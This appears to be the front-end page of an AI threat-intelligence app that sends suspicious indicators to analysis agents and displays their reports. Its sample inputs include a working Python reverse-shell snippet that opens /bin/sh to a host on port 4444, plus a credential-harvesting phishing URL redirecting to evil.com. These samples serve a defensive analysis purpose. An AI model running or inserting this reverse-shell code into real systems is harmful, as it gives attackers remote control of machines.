"use client";

import { useState } from "react";

const SAMPLE_INDICATORS = {
  "Suspicious URL": "https://secure-bankofamerica-login.xyz/auth/verify?token=a8f3k2&redirect=https://evil.com/harvest",
  "Malicious IP": "185.220.101.34\n\nContext: This IP was found in our firewall logs making repeated connections to port 4444 (Metasploit default). 847 connection attempts in the last hour from this single source.",
  "Phishing Domain": "micros0ft-security-alert.com\n\nWHOIS shows registration 2 days ago via Namecheap. DNS points to 45.33.32.156. SSL cert is Let's Encrypt wildcard.",
  "Suspicious Code": `import socket, subprocess, os
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("192.168.1.100", 4444))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
subprocess.call(["/bin/sh", "-i"])`,
};

type ThreatLevel = "critical" | "high" | "medium" | "low" | "safe";

interface AgentResult {
  agentName: string;
  icon: string;
  analysis: string;
  threatLevel: ThreatLevel;
  tokens: { prompt_tokens: number; completion_tokens: number; total_tokens: number };
  duration: number;
}

interface ThreatReport {
  results: AgentResult[];
  summary: string;
  overallThreat: ThreatLevel;
  totalTokens: { prompt_tokens: number; completion_tokens: number; total_tokens: number };
  totalDuration: number;
  iocIndicators: string[];
}

const THREAT_COLORS: Record<ThreatLevel, string> = {
  critical: "#ff4757",
  high: "#ff6b35",
  medium: "#ffa502",
  low: "#00d4aa",
  safe: "#22c55e",
};

const THREAT_LABELS: Record<ThreatLevel, string> = {
  critical: "CRITICAL",
  high: "HIGH",
  medium: "MEDIUM",
  low: "LOW",
  safe: "SAFE",
};

export default function Home() {
  const [input, setInput] = useState("");
  const [context, setContext] = useState("");
  const [report, setReport] = useState<ThreatReport | null>(null);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");
  const [activeTab, setActiveTab] = useState(0);

  const analyze = async () => {
    if (!input.trim()) return;
    setLoading(true);
    setError("");
    setReport(null);

    try {
      const res = await fetch("/api/analyze", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ input: input.trim(), context: context.trim() }),
      });

      if (!res.ok) {
        const data = await res.json();
        throw new Error(data.error || "Analysis failed");
      }

      const data: ThreatReport = await res.json();
      setReport(data);
      setActiveTab(0);
    } catch (err) {
      setError(err instanceof Error ? err.message : "Unknown error");
    } finally {
      setLoading(false);
    }
  };

  return (
    <div style={{ minHeight: "100vh", padding: "24px", maxWidth: "1200px", margin: "0 auto" }}>
      {/* Header */}
      <header style={{ display: "flex", justifyContent: "space-between", alignItems: "center", marginBottom: "48px" }}>
        <div>
          <h1 style={{ fontSize: "24px", fontWeight: 700, margin: 0 }}>
            <span className="gradient-text">MiMo Threat Intel</span>
          </h1>
          <p style={{ color: "#71717a", fontSize: "14px", margin: "4px 0 0" }}>
            AI-Powered Security Threat Analysis
          </p>
        </div>
        <div style={{ display: "flex", alignItems: "center", gap: "16px" }}>
          <div style={{
            padding: "6px 12px",
            borderRadius: "20px",
            background: "rgba(0, 212, 170, 0.1)",
            border: "1px solid rgba(0, 212, 170, 0.3)",
            fontSize: "12px",
            color: "#00d4aa",
          }}>
            3 Agents Active
          </div>
          <span style={{ fontSize: "12px", color: "#52525b" }}>
            Powered by <strong style={{ color: "#a855f7" }}>Xiaomi MiMo v2.5</strong>
          </span>
        </div>
      </header>

      {/* Hero */}
      <div style={{ textAlign: "center", marginBottom: "48px" }}>
        <h2 style={{ fontSize: "42px", fontWeight: 800, margin: "0 0 16px", lineHeight: 1.2 }}>
          Analyze Threats in <span className="gradient-text">Seconds</span>
        </h2>
        <p style={{ color: "#a1a1aa", fontSize: "16px", maxWidth: "600px", margin: "0 auto" }}>
          Paste a suspicious URL, IP address, domain, or code snippet. Three specialized AI agents
          will classify the threat, gather intelligence, and provide mitigation steps.
        </p>
      </div>

      {/* Input Section */}
      <div className="glass-card" style={{ padding: "24px", marginBottom: "24px" }}>
        <div style={{ display: "flex", justifyContent: "space-between", alignItems: "center", marginBottom: "12px" }}>
          <div style={{ display: "flex", alignItems: "center", gap: "8px" }}>
            <div style={{ width: "10px", height: "10px", borderRadius: "50%", background: "#ff4757" }} />
            <div style={{ width: "10px", height: "10px", borderRadius: "50%", background: "#ffa502" }} />
            <div style={{ width: "10px", height: "10px", borderRadius: "50%", background: "#22c55e" }} />
            <span style={{ marginLeft: "12px", fontSize: "13px", color: "#71717a" }}>
              threat indicator · {input.length} chars
            </span>
          </div>
          <div style={{ display: "flex", gap: "8px" }}>
            {Object.keys(SAMPLE_INDICATORS).map((label) => (
              <button
                key={label}
                onClick={() => {
                  const val = SAMPLE_INDICATORS[label as keyof typeof SAMPLE_INDICATORS];
                  if (val.includes("\n\nContext:")) {
                    const [inp, ctx] = val.split("\n\nContext: ");
                    setInput(inp);
                    setContext(ctx);
                  } else {
                    setInput(val);
                    setContext("");
                  }
                }}
                style={{
                  padding: "4px 10px",
                  fontSize: "11px",
                  borderRadius: "6px",
                  border: "1px solid var(--border)",
                  background: "transparent",
                  color: "#a1a1aa",
                  cursor: "pointer",
                }}
              >
                {label}
              </button>
            ))}
          </div>
        </div>

        <textarea
          className="code-input"
          value={input}
          onChange={(e) => setInput(e.target.value)}
          placeholder="Paste suspicious URL, IP address, domain, hash, or code snippet..."
          style={{
            width: "100%",
            height: "140px",
            background: "rgba(0,0,0,0.3)",
            border: "1px solid var(--border)",
            borderRadius: "8px",
            padding: "16px",
            color: "#e4e4e7",
            resize: "vertical",
          }}
        />

        <textarea
          value={context}
          onChange={(e) => setContext(e.target.value)}
          placeholder="Additional context (optional) — where was this found, frequency, associated alerts..."
          style={{
            width: "100%",
            height: "60px",
            marginTop: "12px",
            background: "rgba(0,0,0,0.2)",
            border: "1px solid var(--border)",
            borderRadius: "8px",
            padding: "12px 16px",
            color: "#a1a1aa",
            fontSize: "13px",
            resize: "none",
            fontFamily: "inherit",
          }}
        />

        <button
          onClick={analyze}
          disabled={loading || !input.trim()}
          style={{
            marginTop: "16px",
            width: "100%",
            padding: "14px",
            borderRadius: "8px",
            border: "none",
            background: loading ? "#1e2a36" : "linear-gradient(135deg, #00d4aa, #3b82f6)",
            color: "#fff",
            fontSize: "15px",
            fontWeight: 600,
            cursor: loading ? "not-allowed" : "pointer",
            opacity: !input.trim() ? 0.5 : 1,
          }}
        >
          {loading ? "⟳ Scanning... Agents analyzing threat" : "🔍 Analyze Threat"}
        </button>
      </div>

      {/* Error */}
      {error && (
        <div style={{
          padding: "12px 16px",
          borderRadius: "8px",
          background: "rgba(255, 71, 87, 0.1)",
          border: "1px solid rgba(255, 71, 87, 0.3)",
          color: "#ff4757",
          marginBottom: "24px",
          fontSize: "14px",
        }}>
          ⚠️ {error}
        </div>
      )}

      {/* Results */}
      {report && (
        <div className="animate-fade-in">
          {/* Threat Score Banner */}
          <div
            className="glass-card"
            style={{
              padding: "24px",
              marginBottom: "24px",
              borderLeft: `4px solid ${THREAT_COLORS[report.overallThreat]}`,
            }}
          >
            <div style={{ display: "flex", justifyContent: "space-between", alignItems: "center" }}>
              <div>
                <div style={{ display: "flex", alignItems: "center", gap: "12px" }}>
                  <span style={{
                    padding: "4px 12px",
                    borderRadius: "4px",
                    background: `${THREAT_COLORS[report.overallThreat]}22`,
                    color: THREAT_COLORS[report.overallThreat],
                    fontSize: "13px",
                    fontWeight: 700,
                    letterSpacing: "1px",
                  }}>
                    {THREAT_LABELS[report.overallThreat]}
                  </span>
                  <span style={{ fontSize: "14px", color: "#a1a1aa" }}>Threat Level</span>
                </div>
                <p style={{ margin: "8px 0 0", fontSize: "14px", color: "#d4d4d8", maxWidth: "600px" }}>
                  {report.summary.split("\n")[0]}
                </p>
              </div>
              <div style={{ textAlign: "right", fontSize: "12px", color: "#71717a" }}>
                <div>{report.totalTokens.total_tokens.toLocaleString()} tokens</div>
                <div>{(report.totalDuration / 1000).toFixed(1)}s total</div>
              </div>
            </div>
          </div>

          {/* IOC Indicators */}
          {report.iocIndicators.length > 0 && (
            <div className="glass-card" style={{ padding: "16px 20px", marginBottom: "24px" }}>
              <h3 style={{ fontSize: "13px", color: "#71717a", margin: "0 0 8px", textTransform: "uppercase", letterSpacing: "1px" }}>
                IOC Indicators
              </h3>
              <div style={{ display: "flex", flexWrap: "wrap", gap: "8px" }}>
                {report.iocIndicators.map((ioc, i) => (
                  <code key={i} style={{
                    padding: "4px 8px",
                    borderRadius: "4px",
                    background: "rgba(255, 71, 87, 0.1)",
                    border: "1px solid rgba(255, 71, 87, 0.2)",
                    fontSize: "12px",
                    color: "#ff6b6b",
                  }}>
                    {ioc}
                  </code>
                ))}
              </div>
            </div>
          )}

          {/* Agent Tabs */}
          <div style={{ display: "flex", gap: "8px", marginBottom: "16px" }}>
            {report.results.map((result, i) => (
              <button
                key={i}
                onClick={() => setActiveTab(i)}
                style={{
                  padding: "10px 16px",
                  borderRadius: "8px",
                  border: `1px solid ${activeTab === i ? "var(--primary)" : "var(--border)"}`,
                  background: activeTab === i ? "rgba(0, 212, 170, 0.1)" : "transparent",
                  color: activeTab === i ? "#00d4aa" : "#a1a1aa",
                  cursor: "pointer",
                  fontSize: "13px",
                  fontWeight: 500,
                }}
              >
                {result.icon} {result.agentName}
                <span style={{
                  marginLeft: "8px",
                  padding: "2px 6px",
                  borderRadius: "4px",
                  background: `${THREAT_COLORS[result.threatLevel]}22`,
                  color: THREAT_COLORS[result.threatLevel],
                  fontSize: "10px",
                  fontWeight: 700,
                }}>
                  {THREAT_LABELS[result.threatLevel]}
                </span>
              </button>
            ))}
            <button
              onClick={() => setActiveTab(3)}
              style={{
                padding: "10px 16px",
                borderRadius: "8px",
                border: `1px solid ${activeTab === 3 ? "#a855f7" : "var(--border)"}`,
                background: activeTab === 3 ? "rgba(168, 85, 247, 0.1)" : "transparent",
                color: activeTab === 3 ? "#a855f7" : "#a1a1aa",
                cursor: "pointer",
                fontSize: "13px",
                fontWeight: 500,
              }}
            >
              📋 Executive Brief
            </button>
          </div>

          {/* Agent Content */}
          <div className="glass-card" style={{ padding: "24px" }}>
            {activeTab < 3 ? (
              <div>
                <div style={{ display: "flex", justifyContent: "space-between", marginBottom: "16px" }}>
                  <h3 style={{ margin: 0, fontSize: "16px" }}>
                    {report.results[activeTab].icon} {report.results[activeTab].agentName} Agent
                  </h3>
                  <div style={{ fontSize: "12px", color: "#71717a" }}>
                    {report.results[activeTab].tokens.total_tokens} tokens · {(report.results[activeTab].duration / 1000).toFixed(1)}s
                  </div>
                </div>
                <pre style={{
                  whiteSpace: "pre-wrap",
                  wordBreak: "break-word",
                  fontSize: "13px",
                  lineHeight: 1.7,
                  color: "#d4d4d8",
                  margin: 0,
                  fontFamily: "'JetBrains Mono', monospace",
                }}>
                  {report.results[activeTab].analysis}
                </pre>
              </div>
            ) : (
              <div>
                <h3 style={{ margin: "0 0 16px", fontSize: "16px" }}>📋 Executive Threat Brief</h3>
                <pre style={{
                  whiteSpace: "pre-wrap",
                  wordBreak: "break-word",
                  fontSize: "13px",
                  lineHeight: 1.7,
                  color: "#d4d4d8",
                  margin: 0,
                }}>
                  {report.summary}
                </pre>
              </div>
            )}
          </div>

          {/* Stats Footer */}
          <div style={{
            display: "grid",
            gridTemplateColumns: "repeat(4, 1fr)",
            gap: "12px",
            marginTop: "24px",
          }}>
            {[
              { label: "Total Tokens", value: report.totalTokens.total_tokens.toLocaleString() },
              { label: "Analysis Time", value: `${(report.totalDuration / 1000).toFixed(1)}s` },
              { label: "Agents Used", value: "3 parallel" },
              { label: "IOCs Found", value: report.iocIndicators.length.toString() },
            ].map((stat) => (
              <div key={stat.label} className="glass-card" style={{ padding: "16px", textAlign: "center" }}>
                <div style={{ fontSize: "20px", fontWeight: 700, color: "#00d4aa" }}>{stat.value}</div>
                <div style={{ fontSize: "11px", color: "#71717a", marginTop: "4px" }}>{stat.label}</div>
              </div>
            ))}
          </div>
        </div>
      )}

      {/* Footer */}
      <footer style={{ textAlign: "center", marginTop: "64px", padding: "24px", color: "#52525b", fontSize: "12px" }}>
        Built with Xiaomi MiMo v2.5-Pro · Multi-Agent Threat Intelligence Architecture
      </footer>
    </div>
  );
}
